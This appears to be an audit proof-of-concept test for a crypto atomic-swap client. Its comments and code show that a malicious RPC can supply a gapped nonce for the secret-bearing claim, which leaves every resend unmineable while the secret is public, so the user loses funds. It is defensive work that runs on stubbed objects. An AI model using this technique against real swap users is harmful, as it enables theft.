// FINDING C (Medium): on a SELL the client builds its EVM claim replacement using the nonce, base
// fee and fee estimate returned by m.evmPub -- the configured (untrusted) RPC. The nonce is read
// once into rec.claimNonce and then REUSED verbatim on every subsequent resend; it is never
// re-derived, even after many resends that plainly did not land. A malicious RPC therefore chooses
// the nonce the user signs into the secret-bearing claim. A gapped nonce makes every resend
// unmineable while rec.secretOut is already true (the secret is in the broadcast calldata and public
// in the mempool). On a SELL the resolver reads the secret from the mempool, claims the user's ROOT,
// and refunds its own token lock after expiry: the user loses the ROOT. The resend/fee-bump machinery
// (C-3) does not recover, because it keeps signing the same bad nonce.
//
// Run: node --test audit3/apt/poc-claim-nonce-from-untrusted-rpc.test.mjs
import { test } from "node:test";
import assert from "node:assert/strict";
import { advance } from "../../src/client/swap.mjs";
import { sellRecord, fabricatedEvmLock, stubPub, capturingWallet, DEFAULT } from "./_lib.mjs";

const secret = "d4".repeat(32);
const GAPPED_NONCE = 999; // the real account nonce is ~2; the attacker's RPC reports a gap

function market(pub) {
  const userRoot = { kind: "htlc", state: "open", assetId: "0".repeat(64), expiryFinal: false, expiryHeight: 999999, createdHeight: 1 };
  const tip = { height: 1000, lowHeight: 1000, finalizedHeight: 500 };
  return {
    market: { escrow: "0x" + "ee".repeat(20) },
    timing: DEFAULT, minConfirmations: 1, fromBlock: 0, evmPub: pub,
    iceLock: async () => userRoot, iceStatus: async () => tip,
    iceLockAny: async () => userRoot, iceStatusAny: async () => tip,
  };
}

test("the claim nonce is taken from the untrusted RPC and reused on every resend", async () => {
  const rec = sellRecord({ secret });
  const pub = stubPub(fabricatedEvmLock(rec), { txCount: GAPPED_NONCE, receiptStatus: "reverted" });
  const m = market(pub);
  const wallet = capturingWallet();
  const act = { evm: { pub, wallet, account: wallet.account }, persist: () => {} };

  await advance(m, rec, act); // first send
  assert.equal(rec.claimNonce, GAPPED_NONCE, "the signed nonce is whatever the RPC said");
  assert.equal(rec.secretOut, true, "the secret is already treated as public before it can land");

  await advance(m, rec, act); // resend after the first did not land
  await advance(m, rec, act); // and again

  const claims = wallet.calls.filter((c) => c.functionName === "claim");
  assert.ok(claims.length >= 2, "the claim was re-broadcast");
  assert.ok(claims.every((c) => c.nonce === GAPPED_NONCE), "every resend reuses the same attacker-chosen nonce");
  console.log(`  ${claims.length} claim broadcasts, all at nonce ${GAPPED_NONCE} (never re-derived); secret public, claim unmineable`);
});
